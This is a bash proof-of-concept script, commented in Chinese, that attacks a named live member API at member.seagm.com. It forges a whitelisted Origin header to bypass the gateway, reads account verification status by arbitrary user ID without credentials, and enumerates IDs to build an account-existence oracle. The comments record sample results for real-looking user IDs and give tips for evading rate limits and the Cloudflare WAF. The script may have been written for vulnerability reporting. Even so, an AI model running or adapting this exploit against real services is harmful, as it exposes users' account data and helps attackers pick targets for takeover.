#!/usr/bin/env bash
# member.seagm.com /api/check-user-account-verified
# 伪造 Origin 绕过「项目签名网关」→ 未认证按 uid 读取会员手机/邮箱/密码验证状态
# 并构成账号存在性 oracle。只读。串行间隔 >=13s；有系统代理必须 --noproxy '*'。
#
# 原理：/api/* 前置网关不校验会话，只按 Origin 精确白名单放行。
#       不带 Origin/白名单不命中 → 403302（拦在业务层之前）。
#       手写 Origin: https://pay.seagm.com → 进入业务层，零凭据即可按 uid 查。

H='https://member.seagm.com'
E="$H/api/check-user-account-verified"
ORI='https://pay.seagm.com'    # 网关白名单里的公开项目域，不是凭据
M='seagm'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C="curl -sS --noproxy '*' -A $UA -D - -X POST $E -H Content-Type:application/x-www-form-urlencoded"

echo '=== [0] 阴性基线：不带 Origin（预期 403302 Project Code/metadata required） ==='
curl -sS --noproxy '*' -A "$UA" -D - -X POST "$E" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "uid=620433&merchantCode=$M"
echo; echo

echo '=== [1] 命中：白名单 Origin + 任意 uid，零 Cookie/零签名 ==='
curl -sS --noproxy '*' -A "$UA" -D - -X POST "$E" \
  -H "Origin: $ORI" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "uid=620433&merchantCode=$M"
echo; echo

# 判据：200 且 data.verified_popup 内同时出现
#   Add and verify your Phone   -> 手机未验证
#   task done / E-mail / password -> 已完成的项
#   verified_token               -> 服务端新签发（仅回显，复测状态不变 = 无写入）
# 实测 620433: 200 / 3398B，手机未验证、邮箱+密码已设。

echo '=== [2] 差分矩阵：验证有效/无效 uid（每条间隔 13s 防主机级限频） ==='
for U in 629542 100000 620434 1 9999999; do
  echo "--- uid=$U ---"
  curl -sS --noproxy '*' -A "$UA" -o /tmp/out.$U -w 'HTTP=%{http_code} SIZE=%{size_download}\n' \
    -X POST "$E" -H "Origin: $ORI" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "uid=$U&merchantCode=$M"
  head -c 400 /tmp/out.$U; echo; echo
  sleep 13
done

# 三态判据（实测样本）：
#   200 / 57B   data.verified_popup 为空        -> 有效账号，三项全已验证（629542）
#   200 / ~3.4K data.verified_popup 含 HTML 片段 -> 有效账号，部分未验证（620433 / 100000）
#   200 / 47B   {"code":403101,"message":"Invalid Api Request"} -> uid 不存在/不被接受
#   403302      Project Code/metadata required  -> Origin 不在白名单（网关前置拦下）
# 后两态可区分 => 账号存在性 oracle；结合第一/二态可知手机/邮箱/密码验证姿态。

echo '=== [3] 对照：不要尝试的参数形态（会撞 Cloudflare WAF） ==='
# merchantCode 带引号、verifiedProjects 带 <img onerror> -> 403 / 4830B "Attention Required!"
# 该端点未见写入能力，勿在真实账号上反复重放 verifiedProjects。

# 【失败常见原因】
# - 漏带 Origin 或用了不在白名单的域 -> 403302，不是漏洞不成立。
# - 走系统/平台代理 -> 边缘挑战页或假 200。
# - 请求间隔 <13s -> 主机级限频软页（HTML），换大间隔重试。
# - merchantCode/参数含引号或标签 -> Cloudflare WAF 403。
# - 站点改规则：Origin 白名单收紧或 uid 校验变化 -> 回 403101/403302 一致化。
